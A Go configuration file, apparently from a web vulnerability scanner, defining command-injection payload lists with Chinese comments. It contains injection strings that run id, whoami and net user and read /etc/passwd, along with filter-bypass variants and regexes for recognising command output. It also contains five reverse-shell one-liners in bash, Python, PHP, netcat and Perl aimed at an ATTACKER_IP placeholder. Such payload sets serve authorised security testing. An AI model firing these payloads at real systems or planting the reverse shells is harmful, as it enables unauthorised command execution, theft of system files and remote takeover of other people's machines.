// Package config: rce.go 命令注入 Payload。
package config

// CommandInjectionPayloads 命令注入测试 Payload
var CommandInjectionPayloads = []string{
	";id",
	"|id",
	"&&id",
	"||id",
	";id;",
	"|id|",
	"&id&",
	"\nid\n",
	"`id`",
	"$(id)",
	";whoami",
	"|whoami",
	"&&whoami",
	"`whoami`",
	"$(whoami)",
	";uname -a",
	"|uname -a",
	"&&uname -a",
	";cat /etc/passwd",
	"|cat /etc/passwd",
	"&&cat /etc/passwd",
	";type C:\\Windows\\win.ini",
	"|type C:\\Windows\\win.ini",
	"&&type C:\\Windows\\win.ini",
	";net user",
	"|net user",
	"&&net user",
}

// CommandBypassPayloads 命令注入绕过 Payload
var CommandBypassPayloads = []string{
	";i''d",
	"|i''d",
	";i\"\"d",
	";i\\dd",
	";i${x}d",
	"$()",
	";{}id",
	";i\\d",
	";i\\",
	"d\\",
	";id%",
	";id#",
	";id%00",
	";id%0a",
	";id%0d",
	";id%09",
	";id%20",
}

// CommandInjectionMarkers 命令注入检测标记（用于响应中查找执行结果）
var CommandInjectionMarkers = map[string]string{
	"linux": "uid=",
	"windows": "NT AUTHORITY",
}

// CommandInjectionOutputPatterns 命令执行输出特征
var CommandInjectionOutputPatterns = []string{
	"uid=\\d+\\(\\w+\\) gid=\\d+",  // Linux id
	"root:x:0:0:",                    // /etc/passwd
	"Linux \\S+ \\S+ ",               // uname
	"\\[boot loader\\]",              // boot.ini
	"用户帐户",                        // net user (Windows 中文)
	"Administrator",                  // Windows admin
	"\\d+\\.\\d+\\.\\d+\\.\\d+",      // ip
}

// ReverseShellPayloads 反弹 Shell Payload
var ReverseShellPayloads = []string{
	"bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1",
	"python -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"ATTACKER_IP\",PORT));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call([\"/bin/sh\",\"-i\"])'",
	"php -r '$sock=fsockopen(\"ATTACKER_IP\",PORT);exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
	"nc -e /bin/sh ATTACKER_IP PORT",
	"perl -e 'use Socket;$i=\"ATTACKER_IP\";$p=PORT;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");};'",
}
